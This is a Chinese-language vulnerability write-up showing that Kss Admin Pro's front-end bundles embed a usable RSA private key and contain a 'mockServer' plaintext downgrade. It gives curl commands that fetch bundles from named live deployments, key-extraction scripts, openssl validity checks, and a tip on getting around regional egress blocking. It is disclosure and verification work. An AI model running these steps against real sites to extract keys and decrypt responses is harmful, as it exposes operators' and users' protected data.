# Kss Admin Pro 前端 bundle 硬编码 RSA 私钥 + mockServer 明文降级

## 0. 一句话

后台与商家端 webpack bundle 里直接内联一段 1024-bit RSA PKCS#8 私钥（base64 → 635B DER），前端用它解密服务端返回的加密字段；同时解密函数有 `mockServer` 开关：服务端 `/publicKey` 返回 `mockServer:true` 或 `publicKey` 为空串时，函数直接原样返回入参（即明文），加密保护整体失效。

## 1. 前置

- 目标为 Kss Admin Pro v2.9.0 系（Vue + webpack；后台静态包 `/template/admin/`，商家端 `/template/merchant/default/`）。
- 零账号即可，静态资源无访问控制。
- 该类站点常对境外出口表现为 TLS 握手成功但应用层 0 字节 EOF；需目标所在地出口，或直接用已落盘 bundle 做离线复核。
- 工具：curl、grep、python3、openssl。

## 2. 取 bundle

```bash
H=https://demo.kasushou.com
curl -sk --noproxy '*' -o admin.js    "$H/template/admin/static/js/app.889c08a8.js"
curl -sk --noproxy '*' -o merchant.js "$H/template/merchant/default/static/js/app.6f8ccdb0.js"
curl -sk --noproxy '*' -o admin_buy.js "https://buy.lkami.cn/template/admin/static/js/app.06df4ddc.js"
```

本例指纹（仅作参照，文件名哈希随构建轮换，复现时从首页 `<script src>` 现取）：

- admin：1,529,824B，md5 `a0787e38…`
- 同族 admin（另一部署）：同尺寸，md5 `74496a5e…`
- merchant：1,272,934B，md5 `8b694415…`

## 3. 定位私钥

```bash
grep -bo 'MIIC[A-Za-z0-9+/=]\{600,\}' admin.js | head
```

本例 admin 偏移 843351、merchant 偏移 794525（偏移会随构建变化，只作定位参考）。

```bash
python3 - <<'PY'
import re, base64, hashlib
s = open('admin.js','rb').read().decode('utf-8','ignore')
m = re.search(r'const r="(MIIC[A-Za-z0-9+/=]+)"', s)
der = base64.b64decode(m.group(1))
open('kss_pkcs8.der','wb').write(der)
print(len(der), hashlib.sha256(der).hexdigest())
PY

openssl pkey -inform DER -in kss_pkcs8.der -noout -text | head -3
# 期望：Private-Key: (1024 bit)
openssl pkey -inform DER -in kss_pkcs8.der -check -noout
# 期望：Key is valid
```

判据：DER 长度 635B（PKCS#8）、SHA256 `04dacf6e…80394`、openssl 判为 `Private-Key: (1024 bit)` 且 `Key is valid`。这证明是可用私钥而非随机串/公钥。

## 4. 解密逻辑与 mockServer 降级

bundle 内关键逻辑（函数名/变量名随构建可能变化）：

```js
async function u(t){
  ...
  if (n = r.data.publicKey, r.data.mockServer && (n = ""), "" === n) return t;
  ...
}
...
t.setPrivateKey("-----BEGIN RSA PRIVATE KEY-----" + r + "-----END RSA PRIVATE KEY-----")
```

含义：

- 正常路径：GET `/publicKey`（admin / merchant 各自路由）取公钥，前端生成 AES 密钥、RSA 加密后随请求提交，响应密文用本地私钥解。
- 降级路径：响应带 `mockServer:true` 或 `publicKey==""` → 直接 `return t`，服务端加密被跳过，返回即明文。
- 私钥在前端，任何拿到 bundle 的人都能离线解正常路径的响应密文；`mockServer` 只是让“连私钥都不需要”也能读明文。

## 5. 离线验证（不需要打目标）

```bash
openssl pkey -inform DER -in kss_pkcs8.der -pubout -out kss_pub.pem
printf 'KSS-7d92-roundtrip' > pt.txt
openssl pkeyutl -encrypt -pubin -inkey kss_pub.pem -in pt.txt -out ct.bin
openssl pkeyutl -decrypt -keyform DER -inkey kss_pkcs8.der -in ct.bin
# 期望回显：KSS-7d92-roundtrip
```

往返成功 = 私钥与公钥配对可用。

## 6. 判据汇总

1. bundle 内可 grep 到 `setPrivateKey` 与 `BEGIN RSA PRIVATE KEY` 拼接；
2. base64 解出的 DER 可被 openssl 解析为 1024-bit RSA **私钥**且 `-check` 通过；
3. 解密函数存在 `mockServer` / 空 `publicKey` 时直接 `return t` 的短路；
4. 同一把私钥在 admin 与 merchant 两份 bundle 中重复出现（偏移不同）。

四条同时成立才算命中。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| grep `-----BEGIN` 无命中 | bundle 里是分段拼接，搜 `setPrivateKey` 或长 `MIIC` base64 |
| base64 解不出合法 key | `MIIC` 可能命中公钥/证书；必须校验 DER 长度 635B 且 openssl 判为 private key |
| 按偏移找不到 | 哈希与偏移随发布轮换，以当次 grep 结果为准 |
| 把“前端有公钥”当漏洞 | 公钥公开是正常设计；本条核心是**私钥**与 **mockServer 降级** |
| 拉包 0 字节 | 出口被差别对待，换目标所在地出口；不要判“静态资源不存在” |

## 8. 边界

- 本条是静态代码与密钥材料验证：私钥可用性经本地 OpenSSL 往返证明；未对生产接口发起解密/登录请求，未证明某具体接口回显敏感数据。
- 1024-bit RSA 强度不足；若 `/publicKey` 可从目标取得，同一私钥即可解该实例的正常路径响应。